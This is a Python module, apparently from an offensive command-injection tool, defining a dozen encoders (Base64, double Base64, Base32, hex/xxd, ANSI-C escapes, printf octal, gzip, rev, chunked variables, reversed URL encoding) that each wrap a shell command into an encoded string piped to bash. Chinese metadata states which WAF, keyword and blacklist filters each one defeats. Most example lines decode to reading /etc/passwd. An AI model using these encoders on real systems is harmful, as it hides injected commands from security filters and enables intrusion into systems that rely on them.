"""Category A — encoding techniques."""

from __future__ import annotations

from .base import ObfuscationError, Obfuscator
from .helpers import (
    ALL_SHELLS,
    BASH_ZSH,
    b32encode,
    b64encode,
    gzip_b64encode,
    printf_octal_escape,
    require_nonempty,
    require_single_line_ascii,
    transform_safe_words,
    urlsafe_b64encode,
    ansi_octal_escape,
    ansi_hex_escape,
    ansi_unicode_escape,
)

CATEGORY = "编码类"

_URL_UNRESERVED = set(
    b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-._~"
)


def url_percent_encode(command: str) -> str:
    """RFC 3986 percent-encoding for all bytes outside the unreserved set."""
    return "".join(
        chr(byte) if byte in _URL_UNRESERVED else f"%{byte:02X}"
        for byte in command.encode("utf-8")
    )




class Base64Basic(Obfuscator):
    id = "b64_basic"
    name = "Base64"
    category = CATEGORY
    description = "整条命令 Base64 编码；echo 解码后交给 bash 执行，隐藏明文签名。"
    principle = "把脚本当作数据传递，只有目标端的 base64 与 bash 参与还原。"
    example = "echo Y2F0IC9ldGMvcGFzc3dk|base64 -d|bash"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "semicolon_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "dot_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "path_blacklist",
        "length_limit",
        "regex_waf",
        "http_body_filtered",
    ]
    requires = ["echo", "base64", "bash"]
    risk_note = "依赖目标有 base64；嵌套的 bash 会改变函数/别名和非导出变量可见性。"
    recommend_ranks = {"single_quote_filtered": 4, "quotes_filtered": 2}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return f"echo {b64encode(command)}|base64 -d|bash"


class Base64UrlSafe(Obfuscator):
    id = "b64_urlsafe"
    name = "Base64 URL-safe"
    category = CATEGORY
    description = "使用 - _ 字母表的 Base64，再在运行时用 tr 映射回标准字母表。"
    principle = "转义仅匹配 A-Za-z0-9+/= 的解码/签名规则。"
    example = "echo Y2F0IC9ldGMvcGFzc3dk|tr '_-' '/+'|base64 -d|bash"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "semicolon_filtered",
        "ampersand_filtered",
        "double_quote_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "dot_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "path_blacklist",
        "length_limit",
        "regex_waf",
        "http_body_filtered",
    ]
    requires = ["echo", "tr", "base64", "bash"]
    risk_note = "输出通常不含 -/_，除非载荷本身产生；tr 与单引号仍可能被规则命中。仍需 base64 可解码。"
    avoid_when = ["single_quote_filtered", "quotes_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return f"echo {urlsafe_b64encode(command)}|tr '_-' '/+'|base64 -d|bash"


class Base64Double(Obfuscator):
    id = "b64_double"
    name = "双层 Base64"
    category = CATEGORY
    description = "连续两次 Base64 编码，运行时解码两次后交给 bash。"
    principle = "绕过只做一次解码或只扫描单层 Base64 的过滤器。"
    example = "echo WTJGMElDOWxkR012Y0dGemMzZGs=|base64 -d|base64 -d|bash"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "semicolon_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "dot_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "path_blacklist",
        "length_limit",
        "regex_waf",
        "http_body_filtered",
    ]
    requires = ["echo", "base64", "bash"]
    risk_note = "体积明显增大；目标仍需 base64，且外部 bash 需存在。"
    avoid_when = ["pipe_filtered"]
    recommend_ranks = {"length_limit": 80}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        inner = b64encode(command)
        outer = b64encode(inner)
        return f"echo {outer}|base64 -d|base64 -d|bash"


class Base32Basic(Obfuscator):
    id = "b32_basic"
    name = "Base32"
    category = CATEGORY
    description = "整条命令 Base32 编码，运行时 base32 -d 后交给 bash。"
    principle = "使用不同于 Base64 的字符集与填充，绕过只识别 Base64 特征的规则。"
    example = "echo MNQXIIBPMV2GGL3QMFZXG53E|base32 -d|bash"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "semicolon_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "slash_filtered",
        "dot_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "path_blacklist",
        "regex_waf",
        "http_body_filtered",
    ]
    requires = ["echo", "base32", "bash"]
    risk_note = "依赖目标有 base32（coreutils/busybox 常见但不保证）。"

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return f"echo {b32encode(command)}|base32 -d|bash"


class HexXxd(Obfuscator):
    id = "hex_xxd"
    name = "Hex + xxd"
    category = CATEGORY
    description = "整条命令转成十六进制串，运行时 xxd -r -p 还原后交给 bash。"
    principle = "纯十六进制数据没有命令关键字或引号特征。"
    example = "echo 636174202f6574632f706173737764|xxd -r -p|bash"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "semicolon_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "slash_filtered",
        "dot_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "path_blacklist",
        "regex_waf",
        "http_body_filtered",
    ]
    requires = ["echo", "xxd", "bash"]
    risk_note = "依赖 xxd（vim-common 等包提供）；体积约为原文两倍。"
    avoid_when = ["digits_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        payload = command.encode("utf-8").hex()
        return f"echo {payload}|xxd -r -p|bash"


class AnsiOctal(Obfuscator):
    id = "ansi_octal"
    name = "八进制 ANSI-C 引用"
    category = CATEGORY
    description = "把安全的裸词（命令名、路径）写成 $'\\ooo' 八进制字节序列。"
    principle = "Shell 在解析阶段把 ANSI-C 引用还原成一个单词，明文关键字不出现。"
    example = "$'\\143\\141\\164' $'\\057\\145\\164\\143\\057\\160\\141\\163\\163\\167\\144'"
    shell_compatibility = BASH_ZSH
    applicable_when = [
        "semicolon_filtered",
        "ampersand_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "slash_filtered",
        "dot_filtered",
        "uppercase_filtered",
        "lowercase_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "path_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "$'...' 不是 POSIX sh/dash 语法；引号与反斜杠仍字面出现。仅变换裸词，不改带引号/通配符的参数。"
    avoid_when = ["backslash_filtered", "dollar_filtered", "digits_filtered"]
    recommend_ranks = {"uppercase_filtered": 1, "lowercase_filtered": 1}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return transform_safe_words(command, lambda word: "$'" + ansi_octal_escape(word) + "'")


class AnsiHex(Obfuscator):
    id = "ansi_hex"
    name = "ANSI-C 十六进制引用"
    category = CATEGORY
    description = "把安全的裸词写成 $'\\xHH' 十六进制字节序列。"
    principle = "十六进制转义在 Shell 解析阶段还原，隐藏命令名与路径明文。"
    example = "$'\\x63\\x61\\x74' $'\\x2f\\x65\\x74\\x63\\x2f\\x70\\x61\\x73\\x73\\x77\\x64'"
    shell_compatibility = BASH_ZSH
    applicable_when = [
        "semicolon_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "slash_filtered",
        "dot_filtered",
        "uppercase_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "path_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "使用 $'...' 与反斜杠；dash/sh 不支持。仅变换安全的裸词。若过滤规则连 $'...' 都拦截，请改用 Base64/变量拆分。"
    avoid_when = ["backslash_filtered", "dollar_filtered"]
    recommend_ranks = {"single_quote_filtered": 2, "quotes_filtered": 1, "double_quote_filtered": 2, "path_blacklist": 2}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return transform_safe_words(command, lambda word: "$'" + ansi_hex_escape(word) + "'")


class AnsiUnicode(Obfuscator):
    id = "ansi_unicode"
    name = "Unicode ANSI-C 引用"
    category = CATEGORY
    description = "把安全的裸词写成 $'\\uHHHH' / $'\\UHHHHHHHH' 代码点转义。"
    principle = "用 Unicode 代码点转义避开 ASCII 关键字与路径签名。"
    example = "$'\\u0063\\u0061\\u0074' $'\\u002f\\u0065\\u0074\\u0063\\u002f\\u0070\\u0061\\u0073\\u0073\\u0077\\u0064'"
    shell_compatibility = BASH_ZSH
    applicable_when = [
        "semicolon_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "quotes_filtered",
        "slash_filtered",
        "dot_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "path_blacklist",
        "regex_waf",
    ]
    requires = []
    risk_note = "\\u 需要 Bash 4.2+（或支持该写法的 zsh）；dash/sh 不支持。仅变换安全的裸词。"
    avoid_when = ["backslash_filtered", "dollar_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return transform_safe_words(command, lambda word: "$'" + ansi_unicode_escape(word) + "'")


class PrintfConstruct(Obfuscator):
    id = "printf_bytes"
    name = "printf 构造整条命令"
    category = CATEGORY
    description = "将整条命令逐字节转成 printf %b 的八进制转义，再通过管道交给 bash。"
    principle = "运行时由 printf 构造脚本内容，原文完全不出现。"
    example = "printf '%b' \"\\0143\\0141\\0164\\0040\\0057\\0145\\0164\\0143\\0057\\0160\\0141\\0163\\0163\\0167\\0144\"|bash"
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "semicolon_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "dollar_filtered",
        "brace_filtered",
        "slash_filtered",
        "dot_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "path_blacklist",
        "regex_waf",
        "http_body_filtered",
    ]
    requires = ["printf", "bash"]
    risk_note = "依赖 printf 支持 %b 与 \\0ddd（POSIX 指定）；命令仍交给 bash。引号与数字较多，会被相应过滤规则命中。"
    avoid_when = ["quotes_filtered", "double_quote_filtered", "digits_filtered", "backslash_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        payload = printf_octal_escape(command)
        return f"printf '%b' \"{payload}\"|bash"


class GzipBase64(Obfuscator):
    id = "gzip_b64"
    name = "gzip + Base64"
    category = CATEGORY
    description = "先 gzip 压缩整条命令再 Base64，运行时反向解码和解压。"
    principle = "压缩同时改变长度与字节分布，降低基于固定长度的签名命中。"
    example = ""
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "semicolon_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "path_blacklist",
        "regex_waf",
        "http_body_filtered",
    ]
    requires = ["echo", "base64", "gzip", "bash"]
    risk_note = "依赖 gzip 与 base64；Base64 串通常以 H4sI 开头，可能被专项签名识别。"
    avoid_when = ["pipe_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        return f"echo {gzip_b64encode(command)}|base64 -d|gzip -d|bash"


class RevBase64(Obfuscator):
    id = "rev_b64"
    name = "rev + Base64"
    category = CATEGORY
    description = "先反转单行 ASCII 命令再 Base64，运行时解码后用 rev 反转回来。"
    principle = "两次不同变换叠加，破坏只识别单层编码的规则。"
    example = ""
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "semicolon_filtered",
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "backslash_filtered",
        "dollar_filtered",
        "brace_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "path_blacklist",
        "regex_waf",
        "http_body_filtered",
    ]
    requires = ["echo", "base64", "rev", "bash"]
    risk_note = "仅支持单行 ASCII；含换行或非 ASCII 时逐行/逐字节反转不等价。"
    avoid_when = ["pipe_filtered"]

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        require_single_line_ascii(command, "rev + Base64")
        return f"echo {b64encode(command[::-1])}|base64 -d|rev|bash"


class Base64VariableChunks(Obfuscator):
    id = "b64_var_chunks"
    name = "变量分段 Base64"
    category = CATEGORY
    description = "将 Base64 串切成多段存入变量，运行时拼接后解码执行。"
    principle = "拆开长编码串，避免单一长 Base64 签名或长度阈值。"
    example = ""
    shell_compatibility = ALL_SHELLS
    applicable_when = [
        "ampersand_filtered",
        "single_quote_filtered",
        "double_quote_filtered",
        "backslash_filtered",
        "brace_filtered",
        "dot_filtered",
        "keyword_blacklist",
        "command_blacklist",
        "path_blacklist",
        "length_limit",
        "regex_waf",
        "http_body_filtered",
    ]
    requires = ["echo", "base64", "bash"]
    risk_note = "使用分号与 $ 变量语法；变量名可能与环境冲突（使用 _b* 前缀）。Base64 的可打印字符在赋值中安全，但仍是编码特征。"
    avoid_when = ["semicolon_filtered", "dollar_filtered", "digits_filtered", "pipe_filtered"]
    recommend_ranks = {"length_limit": 90}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        encoded = b64encode(command)
        chunks = [encoded[index : index + 12] for index in range(0, len(encoded), 12)]
        names = [f"_b{index}" for index in range(len(chunks))]
        assignments = "; ".join(f"{name}={chunk}" for name, chunk in zip(names, chunks))
        joined = "$" + "$".join(names)
        return f"{assignments}; echo {joined}|base64 -d|bash"


class UrlReverse(Obfuscator):
    id = "url_rev"
    name = "反向 URL 编码（%XX + 反转）"
    category = CATEGORY
    description = "先做百分号 URL 编码，再反转编码串；运行时 rev 还原、sed 把 %XX 变成 \\xHH，并由 bash 的 printf %b 解码后交给 bash 执行。"
    principle = "URL 百分号编码所有非 unreserved 字节；反转字符串使明文特征消失，目标端逆序还原并解码。"
    example = ""
    shell_compatibility = BASH_ZSH
    applicable_when = [
        "keyword_blacklist", "command_blacklist", "path_blacklist", "regex_waf",
        "http_body_filtered", "length_limit",
    ]
    requires = ["rev", "sed", "printf", "bash"]
    risk_note = "仅支持 Bash/Zsh（printf %b 的 \\xHH 在 dash 内置 printf 中不生效）；依赖 rev、sed 和目标端 bash。URL 编码结果反转后会失去可读性，载荷体积增大。若规则过滤 %、反斜杠、$ 或引号，本技术会命中或失效。"
    avoid_when = [
        "pipe_filtered", "dollar_filtered", "backslash_filtered", "single_quote_filtered",
        "double_quote_filtered", "quotes_filtered", "space_filtered",
    ]
    recommend_ranks = {"length_limit": 95}

    def obfuscate(self, command: str) -> str:
        require_nonempty(command)
        encoded = url_percent_encode(command)
        reversed_encoded = encoded[::-1]
        return (
            "printf %b "
            f"\"$(printf %s {reversed_encoded}|rev|sed 's/%/\\\\x/g')\""
            "|bash"
        )
